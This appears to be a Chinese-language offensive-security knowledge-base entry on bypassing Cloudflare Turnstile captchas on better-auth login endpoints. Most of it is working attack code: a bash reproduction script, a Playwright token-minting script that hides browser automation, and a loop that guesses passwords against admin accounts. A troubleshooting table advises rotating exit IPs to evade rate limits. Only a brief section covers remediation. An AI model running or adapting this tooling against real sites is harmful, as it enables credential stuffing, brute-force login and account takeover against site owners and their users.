## 一、漏洞面（判据先行）

better-auth 系站点的登录端点：

```
POST /api/auth/sign-in/email
Content-Type: application/json
x-captcha-response: <Turnstile token>

{"email":"<EMAIL>","password":"<PASSWORD>"}
```

它把 Cloudflare Turnstile 作为唯一的反自动化门禁，而 sitekey 由公开接口下发：

```
GET /api/security/turnstile     → 200 {"enabled":true,"siteKey":"0x4AAAAAAE_kg-DyXscE6kQS"}
```

失效点有两层：

1. **token 不按场景绑定**：服务端调 `siteverify` 只校验 token 有效（sitekey 匹配、未过期、未复用），不比对 `action` / `cdata`，也不校验来源页面。因此**公开的、未登录的 `/login` 页解出来的 token，可以直接用在 `/api/auth/sign-in/email` 这个 API 端点上**——前端页面与 API 端点之间没有一次性挑战绑定。
2. **无失败节流**：同一邮箱连续失败不返回 429、不锁定账号（实测 6 次失败、60s 窗口内无任何降速），绕过 captcha 后就是无限口令尝试。

## 二、完整复现脚本（bash + node，零账号）

```bash
#!/usr/bin/env bash
# turnstile_cross_scene_login_bypass.sh
# 用法: bash turnstile_cross_scene_login_bypass.sh https://TARGET
set -u
T="${1:-https://TARGET}"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36'
H=(-H 'Content-Type: application/json' -A "$UA")

echo "== [0] 取 sitekey =="
curl -s --noproxy '*' -A "$UA" "$T/api/security/turnstile"; echo

echo "== [1] 阴性基线：不带 token =="
curl -s -o /tmp/r1 -w '%{http_code} ' "${H[@]}" \
  -X POST "$T/api/auth/sign-in/email" \
  --data '{"email":"probe@example.com","password":"zzq-NotAReal-a1b2c3"}'; cat /tmp/r1; echo
# 期望 400 {"code":"MISSING_RESPONSE","message":"Missing CAPTCHA response"}

echo "== [2] 阴性基线：假 token =="
curl -s -o /tmp/r2 -w '%{http_code} ' "${H[@]}" \
  -H 'x-captcha-response: zzq-fake-token-000' \
  -X POST "$T/api/auth/sign-in/email" \
  --data '{"email":"probe@example.com","password":"zzq-NotAReal-a1b2c3"}'; cat /tmp/r2; echo
# 期望 403 {"code":"VERIFICATION_FAILED","message":"Captcha verification failed"}

echo "== [3] 铸 token（headed Chromium） =="
xvfb-run -a node get_token.js "$T/login" > /tmp/tok 2>/tmp/tok.err
TOK=$(tail -1 /tmp/tok | tr -d '\r\n')
echo "token_len=${#TOK}"
[ "${#TOK}" -gt 200 ] || { echo "铸 token 失败：" ; tail -5 /tmp/tok.err; exit 1; }

echo "== [4] 实验组：跨场景 token =="
curl -s -o /tmp/r3 -w '%{http_code} ' "${H[@]}" \
  -H "x-captcha-response: $TOK" \
  -X POST "$T/api/auth/sign-in/email" \
  --data '{"email":"probe@example.com","password":"zzq-NotAReal-a1b2c3"}'; cat /tmp/r3; echo
# 期望 401 {"code":"INVALID_EMAIL_OR_PASSWORD"}  → captcha 已被绕过
```

`get_token.js`（Playwright，headed）：

```js
// node get_token.js https://TARGET/login
const { chromium } = require('playwright');
const url = process.argv[2];
const UA  = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36';

(async () => {
  const b = await chromium.launch({
    headless: false,                                  // 必须 headed（xvfb-run 下跑），headless 会被卡在 "Checking your Browser…"
    executablePath: process.env.CHROME || '/snap/bin/chromium',
    chromiumSandbox: false,
    args: ['--no-sandbox','--disable-dev-shm-usage','--disable-blink-features=AutomationControlled']
  });
  const ctx = await b.newContext({
    userAgent: UA, locale: 'en-US', viewport: { width: 1366, height: 900 },
    ignoreHTTPSErrors: true                      // 若经代理/直连 IP，按需
  });
  await ctx.addInitScript(() => {
    Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
  });
  const p = await ctx.newPage();
  await p.goto(url, { waitUntil: 'domcontentloaded', timeout: 90000 });

  let tok = '';
  for (let i = 0; i < 40 && !tok; i++) {          // ≤40s，实测 15–25s 解出
    await p.waitForTimeout(1000);
    tok = await p.evaluate(() => {
      const el = document.querySelector('input[name="cf-turnstile-response"]');
      return el ? el.value : '';
    });
  }
  process.stdout.write(tok + '\n');
  await b.close();
  process.exit(tok ? 0 : 1);
})().catch(e => { console.error('ERR', e.message); process.exit(2); });
```

## 三、判据表

| 场景 | HTTP | body code | 含义 |
|---|---|---|---|
| 不带 `x-captcha-response` | 400 | `MISSING_RESPONSE` | captcha 前置存在（阴性基线） |
| 假 token | 403 | `VERIFICATION_FAILED` | 服务端确实在调 siteverify |
| 公开页解出的真 token | **401** | `INVALID_EMAIL_OR_PASSWORD` | **绕过成立**：已进入口令校验层 |
| 真 token + 正确口令 | 200 | — | 登录成功（通常伴 `Set-Cookie`） |
| 真 token 但被 IP 限流 | 429 | — | 站点另有 IP 层限流，降速或换出口 |

**判据核心是状态码迁移：403 → 401。** 401 不是失败，是「captcha 已消失、只剩业务逻辑」的信号。

## 四、批量口令尝试

每轮必须重新铸 token（一次性），实测节奏约 8s/次：

```bash
for pw in 'admin123456' 'Sm0ne@2026!x' 'Evvcv@2026'; do
  for u in 'admin@example.com' 'support@example.com'; do
    TOK=$(xvfb-run -a node get_token.js "$T/login" | tail -1)
    code=$(curl -s -o /tmp/b -w '%{http_code}' -A "$UA" \
      -H 'Content-Type: application/json' -H "x-captcha-response: $TOK" \
      -X POST "$T/api/auth/sign-in/email" \
      --data "{\"email\":\"$u\",\"password\":\"$pw\"}")
    echo "$u $pw -> $code $(cat /tmp/b)"
    grep -q 'set-cookie' <(curl -sI -A "$UA" -H "x-captcha-response: $TOK" \
      -X POST "$T/api/auth/sign-in/email" --data-raw "{\"email\":\"$u\",\"password\":\"$pw\"}") && echo HIT
    sleep 8
  done
done
```

> 实际批量时把 `xvfb-run` 常驻（先起 `Xvfb :99` 并 `export DISPLAY=:99`），复用同一个 Chromium 实例逐枚取 token，比每次冷启动快一个数量级。

## 五、失败常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| token 长度 0、页面长时间停在 "Checking your Browser…" | 用了 headless | 改 `headless:false` + `xvfb-run -a`（或 `Xvfb :99` + `DISPLAY=:99`） |
| 铸出 token 但请求仍 403 `VERIFICATION_FAILED` | token 已被用过 / 过期（约 300s）/ 与当前出口 IP 或 UA 不匹配 | 每次请求现铸一枚；确保铸 token 与发请求用**同一出口、同一 UA** |
| 直接 curl 复放别人给的 token 一律 403 | Turnstile token 有 UA/IP 弱绑定、且一次性 | 只能在本机现场铸 |
| 400 `MISSING_RESPONSE` | 请求头字段名不对（不同站可能用 `cf-turnstile-response` body 字段） | 按前端代码确认是 header `x-captcha-response` 还是 body 字段 |
| 403 且 body 是 Cloudflare HTML 挑战页 | 被 CF 边缘 challenge（IP 脏/指纹异常） | 换干净出口，或全程走同一浏览器 context 内 fetch |
| 连续几次后 429 | 站点在 captcha 之外另有 IP/账号限流 | 降速到 ≥10s、轮换出口、减少同账号次数 |
| `/api/security/turnstile` 404 | 不是这套实现（sitekey 走别的路径） | 去 `/login` 的 HTML/JS 里 grep `0x4AAAAA` 取 sitekey |

## 六、影响与修复视角

- 影响：登录反自动化形同虚设 → 凭据填充 / 弱口令尝试 / 账号枚举（由 401 文案差异）全部可脚本化；若同站注册、找回密码也共用这枚全局 sitekey，则同样失效。
- 修复：`turnstile.render` 传 `action:'sign-in'` 和 `cdata:<绑定值>`，服务端 `siteverify` 时带上同参数并比对返回的 `action`/`cdata`；再加服务端滑动窗口限流（按账号 + 按 IP）、失败计数锁定。仅靠"token 有效"这一条永远挡不住无头浏览器。

## 七、同族条目

- kb id=1122：Turnstile 站点 headful + Xvfb 取 token 的通用方法（本条的 token 铸造手段）。
- kb id=1230：WordPress 自研插件把 Turnstile 当唯一门禁、服务端只验有效性的同类失效（不同技术栈，可对照组装报告）。